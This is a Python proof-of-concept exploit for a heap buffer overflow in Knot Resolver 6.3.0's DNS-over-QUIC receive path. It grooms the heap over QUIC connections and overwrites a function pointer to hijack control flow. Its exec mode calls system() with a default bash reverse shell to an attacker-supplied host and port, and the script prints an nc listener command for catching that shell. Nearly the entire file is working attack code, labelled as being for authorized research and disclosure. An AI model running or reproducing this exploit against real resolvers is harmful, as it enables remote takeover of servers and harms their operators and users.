#!/usr/bin/env python3
# SPDX-License-Identifier: MIT
"""
Knot Resolver 6.3.0 -- DNS-over-QUIC heap buffer overflow -> RCE (PoC)
=====================================================================

A single anonymous QUIC connection carrying six DoQ STREAM frames drives the
per-connection input buffer (`pers_inbuf`) through five jemalloc size classes
and performs a controlled out-of-bounds write into the adjacent 6144-class slab
slot. When that neighbouring slot holds a libgnutls cleanup handler (arranged by
lightweight connection grooming), the overflow overwrites a function pointer and
its argument, yielding attacker-controlled RIP + RDI at connection teardown.

Root cause (daemon/quic_conn.c, kr_recv_stream_data_cb): the receive path grows
the reassembly buffer with `pers_inbuf.size += datalen` instead of assigning the
new total length. The accumulated drift makes a final frame bypass the realloc
check while jemalloc still enforces the real slab boundary, so the trailing
memcpy runs off the end of the object.

This PoC is deliberately scoped to demonstrate the memory-corruption -> control-
flow -> code-execution primitive. It assumes ASLR is DISABLED on the target
(`kernel.randomize_va_space = 0`) so that the deterministic heap/libc addresses
can be resolved with a one-time local probe. Defeating ASLR is an orthogonal
problem and is intentionally out of scope here.

Modes
-----
  probe : send five escalation frames only (no OOB write) so an external gdb
          oracle can capture the deterministic `pers_inbuf` address. Benign.
  rip   : overflow with 0xDEADBEEF sentinels to demonstrate raw RIP/RDI control
          (target crashes with the controlled instruction pointer). No addrs
          required.
  exec  : full RCE -- inject a shell command into the corrupted slot and route
          system() to it. The default payload is a reverse shell to
          --lhost:--lport. Requires --slot1 (from the probe). With --system it
          runs fully remotely (no /proc, gdb or readelf on the target); without
          it, the target's libc base is read locally for convenience.

Both addresses are deterministic with ASLR off, so the exec attack can be fired
entirely over the network from a remote host -- no information leak required.

Authorized security research / coordinated disclosure use only.
"""
import argparse
import asyncio
import random
import ssl
import struct
import subprocess
import sys

from aioquic.asyncio.client import connect
from aioquic.quic.configuration import QuicConfiguration


def _silence_aioquic_gc(unraisable):
    # aioquic's StreamWriter.__del__ re-sends FIN when a stream is garbage
    # collected, which trips "cannot call write() after FIN". It is harmless
    # (the FIN we wanted was already sent); swallow only that specific noise.
    exc = unraisable.exc_value
    if isinstance(exc, AssertionError) and "after FIN" in str(exc):
        return
    sys.__unraisablehook__(unraisable)


sys.unraisablehook = _silence_aioquic_gc

LIBC_PATH = "/lib/x86_64-linux-gnu/libc.so.6"

# --- 6144-class overflow geometry (empirically validated on the reference build) ---
OOB_BODY_LEN = 1198       # bytes written by the final frame's memcpy
SLOT_DELTA = 6144         # distance from pers_inbuf base to the adjacent slot
# Offsets are relative to slot+1 (the neighbouring gnutls handler object).
OFF_CMD = 0x40            # command string lands here (avoids the object's node ptr)
OFF_SENTINEL0 = 0xb8      # dispatch argument -> becomes RDI
OFF_TARGET = 0x110        # dispatch pointer  -> becomes RIP
OFF_GATE = 0x174          # non-zero gates the dispatch call
OFF_POST_MEMSET = (0x1c8, 0x1dc, 0x200)  # zeroed to avoid a giant post-call memset
OFF_GATE2 = 0x2c4         # zeroed to skip the second dispatch (clean return)
# Position of slot+1 inside the OOB body: body[384..] maps to slot+1[0..].
BODY_SLOT_BASE = 384
CMD_MAX = OFF_SENTINEL0 - OFF_CMD        # room for the injected command


def dns_query():
    """A well-formed DNSKEY query used to keep groom streams realistic."""
    qid = random.randint(0, 0xffff)
    pkt = (struct.pack(">HHHHHH", qid, 0x0120, 1, 0, 0, 1)
           + b"\x00" + struct.pack(">HH", 48, 1)
           + b"\x00" + struct.pack(">HHIH", 41, 4096, 0x8000, 0))
    return len(pkt).to_bytes(2, "big") + pkt


def libc_base_of(pid):
    for line in open(f"/proc/{pid}/maps"):
        if "libc.so" in line:
            return int(line.split("-")[0], 16)
    raise RuntimeError(f"libc mapping not found for pid {pid}")


def dynsym_offset(name, lib=LIBC_PATH):
    out = subprocess.check_output(["readelf", "--dyn-syms", lib]).decode()
    for line in out.splitlines():
        parts = line.split()
        if len(parts) >= 8 and parts[7].split("@")[0] == name:
            return int(parts[1], 16)
    raise RuntimeError(f"symbol {name} not found in {lib}")


class GroomConn:
    """A short-lived connection whose freed input buffers seed the target slab."""

    def __init__(self, host, port):
        self.host, self.port = host, port
        self.cm = self.proto = None

    async def open(self, streams=4):
        cfg = QuicConfiguration(is_client=True, alpn_protocols=["doq"])
        cfg.verify_mode = ssl.CERT_NONE
        cfg.idle_timeout = 30.0
        cfg.max_data = 4096
        cfg.max_stream_data = 1024
        cfg.max_datagram_size = 1500
        self.cm = connect(self.host, self.port, configuration=cfg)
        self.proto = await self.cm.__aenter__()
        for _ in range(streams):
            sid = self.proto._quic.get_next_available_stream_id(False)
            self.proto._quic.send_stream_data(sid, dns_query(), end_stream=True)
        self.proto.transmit()

    async def close(self):
        try:
            await self.cm.__aexit__(None, None, None)
        except Exception:
            pass


async def _flush(proto, sid, data, fin, settle=0.06):
    proto._quic.send_stream_data(sid, data, end_stream=fin)
    proto.transmit()
    await asyncio.sleep(settle)


def build_exec_payload(slot1_addr, system_addr, command):
    """OOB body that runs system(command) once, then returns cleanly."""
    cmd = command.encode() + b"\x00"
    if len(cmd) > CMD_MAX:
        raise ValueError(f"command too long ({len(cmd)} > {CMD_MAX} bytes)")

    out = bytearray(OOB_BODY_LEN)
    out[0:BODY_SLOT_BASE] = b"\xAA" * BODY_SLOT_BASE      # own-slot tail (ignored)

    def put(off, data):                                   # write at slot+1[off]
        out[BODY_SLOT_BASE + off: BODY_SLOT_BASE + off + len(data)] = data

    put(0x00, b"\x00" * 0xb8)                             # clear leading fields
    put(OFF_CMD, cmd)                                     # /bin/sh -c <command>
    put(OFF_SENTINEL0, struct.pack("<Q", slot1_addr + OFF_CMD))  # RDI = &command
    put(OFF_TARGET, struct.pack("<Q", system_addr))      # RIP = system()
    put(OFF_GATE, struct.pack("<I", 1))                  # enable the dispatch
    for off in OFF_POST_MEMSET:                           # avoid post-call memset SEGV
        put(off, struct.pack("<I", 0))
    put(OFF_GATE2, struct.pack("<I", 0))                 # skip the second dispatch
    return bytes(out)


def build_rip_payload(rip=0xDEADBEEFDEADBEEF, rdi=0xCAFEBABECAFEBABE):
    """OOB body that proves raw RIP/RDI control (target crashes at `rip`)."""
    out = bytearray(OOB_BODY_LEN)
    out[0:BODY_SLOT_BASE] = b"\xAA" * BODY_SLOT_BASE
    out[BODY_SLOT_BASE:BODY_SLOT_BASE + 0xb8] = b"\x00" * 0xb8
    out[BODY_SLOT_BASE + OFF_SENTINEL0: BODY_SLOT_BASE + OFF_SENTINEL0 + 8] = struct.pack("<Q", rdi)
    out[BODY_SLOT_BASE + OFF_TARGET: BODY_SLOT_BASE + OFF_TARGET + 8] = struct.pack("<Q", rip)
    out[BODY_SLOT_BASE + OFF_GATE: BODY_SLOT_BASE + OFF_GATE + 4] = struct.pack("<I", 1)
    return bytes(out)


async def _escalate(proto, sid):
    """F1..F5: drive pers_inbuf 1280 -> 1536 -> 3072 -> 5120 -> 6144 class."""
    await _flush(proto, sid, b"\x00\x00" + b"A" * 6, fin=False)          # F1: 8 B
    for marker in (b"BB", b"CC", b"DD", b"EE"):                          # F2..F5
        await _flush(proto, sid, marker + bytes((0x40 + i) & 0xff for i in range(1438)), fin=False)


async def run_probe(host, port):
    """Send only the escalation frames so an external oracle can read pers_inbuf."""
    cfg = QuicConfiguration(is_client=True, alpn_protocols=["doq"])
    cfg.verify_mode = ssl.CERT_NONE
    cfg.max_datagram_size = 1500
    cfg.idle_timeout = 20.0
    cfg.max_data = 64 * 1024
    cfg.max_stream_data = 32 * 1024
    async with connect(host, port, configuration=cfg) as proto:
        sid = proto._quic.get_next_available_stream_id(False)
        await _escalate(proto, sid)
        await asyncio.sleep(0.5)


async def run_attack(host, port, payload, n_groom, n_close, qpc):
    grooms = [GroomConn(host, port) for _ in range(n_groom)]
    await asyncio.gather(*(g.open(qpc) for g in grooms), return_exceptions=True)
    await asyncio.sleep(0.4)
    await asyncio.gather(*(g.close() for g in grooms[:n_close]), return_exceptions=True)
    await asyncio.sleep(0.15)

    cfg = QuicConfiguration(is_client=True, alpn_protocols=["doq"])
    cfg.verify_mode = ssl.CERT_NONE
    cfg.max_datagram_size = 1500
    cfg.idle_timeout = 20.0
    cfg.max_data = 64 * 1024
    cfg.max_stream_data = 32 * 1024
    try:
        async with connect(host, port, configuration=cfg) as proto:
            sid = proto._quic.get_next_available_stream_id(False)
            await _escalate(proto, sid)
            await _flush(proto, sid, b"\xFF\xFF" + payload, fin=True)     # F6: OOB write
            await asyncio.sleep(2.5)
    finally:
        await asyncio.gather(*(g.close() for g in grooms[n_close:]), return_exceptions=True)


def kresd_pid():
    return subprocess.check_output(["pidof", "/usr/sbin/kresd"]).strip().decode().split()[0]


async def main():
    ap = argparse.ArgumentParser(description="Knot Resolver 6.3.0 DoQ heap overflow PoC")
    ap.add_argument("mode", choices=("probe", "rip", "exec"))
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8853)
    ap.add_argument("--slot1", help="slot+1 address (exec mode), e.g. 0x7ffff66c5000")
    ap.add_argument("--system", default=None,
                    help="absolute address of libc system() (exec mode). If given, the "
                         "attack is fully remote -- no /proc, gdb or readelf on the target. "
                         "Deterministic with ASLR off, e.g. 0x7ffff746a490 on the reference build.")
    ap.add_argument("--lhost", default="10.0.2.2", help="reverse-shell callback host")
    ap.add_argument("--lport", type=int, default=4444, help="reverse-shell callback port")
    ap.add_argument("--command", default=None,
                    help="override the payload command (default: a reverse shell to --lhost:--lport)")
    ap.add_argument("--rounds", type=int, default=1, help="attack iterations")
    ap.add_argument("--groom", type=int, default=16, help="grooming connections")
    ap.add_argument("--close", type=int, default=8, help="groom connections freed before firing")
    ap.add_argument("--qpc", type=int, default=4, help="streams per groom connection")
    args = ap.parse_args()

    if args.mode == "probe":
        print(f"[*] probe: five escalation frames to {args.host}:{args.port} "
              f"(no OOB write) x{args.rounds}", flush=True)
        for _ in range(args.rounds):
            await run_probe(args.host, args.port)
        print("[+] probe traffic sent; read pers_inbuf from the gdb oracle log", flush=True)
        return

    if args.mode == "rip":
        payload = build_rip_payload()
        pid = kresd_pid()
        print(f"[*] rip: kresd pid={pid}  RIP=0xdeadbeefdeadbeef RDI=0xcafebabecafebabe", flush=True)
        for r in range(args.rounds):
            await run_attack(args.host, args.port, payload, args.groom, args.close, args.qpc)
            new = kresd_pid() if _alive() else "DEAD"
            print(f"    round {r+1}: kresd {pid} -> {new}  crashed={new != pid}", flush=True)
            pid = new if new != "DEAD" else pid
        print("[+] inspect the core dump / dmesg: RIP should equal 0xdeadbeefdeadbeef", flush=True)
        return

    # exec
    if not args.slot1:
        ap.error("exec mode requires --slot1 (run 'probe' + gdb oracle first)")
    slot1 = int(args.slot1, 0)

    # Remote mode: --system given -> resolve nothing locally, attack over the wire.
    # Local mode:  no --system   -> read the running target's libc for convenience.
    remote = args.system is not None
    if remote:
        system_addr = int(args.system, 0)
    else:
        pid = kresd_pid()
        system_addr = libc_base_of(pid) + dynsym_offset("system")

    # Default payload is a reverse shell; success shows up on the attacker's listener.
    command = args.command or f'bash -c "bash -i >& /dev/tcp/{args.lhost}/{args.lport} 0>&1"'

    print(f"[*] exec: target={args.host}:{args.port}  slot+1={slot1:#x}  "
          f"system={system_addr:#x}  mode={'remote' if remote else 'local'}", flush=True)
    print(f"[*] payload: {command}", flush=True)
    if not args.command:
        print(f"[*] catch it with:  nc -lvnp {args.lport}   (on {args.lhost})", flush=True)
    payload = build_exec_payload(slot1, system_addr, command)

    for r in range(args.rounds):
        print(f"    [{r+1}/{args.rounds}] firing (watch your listener)...", flush=True)
        try:
            await run_attack(args.host, args.port, payload, args.groom, args.close, args.qpc)
        except Exception as e:
            print(f"    [{r+1}/{args.rounds}] transport error {e!r}", flush=True)
        await asyncio.sleep(1.0)
    print("[+] done; a caught shell on your listener is the proof of execution", flush=True)


def _alive():
    try:
        kresd_pid()
        return True
    except Exception:
        return False


if __name__ == "__main__":
    asyncio.run(main())
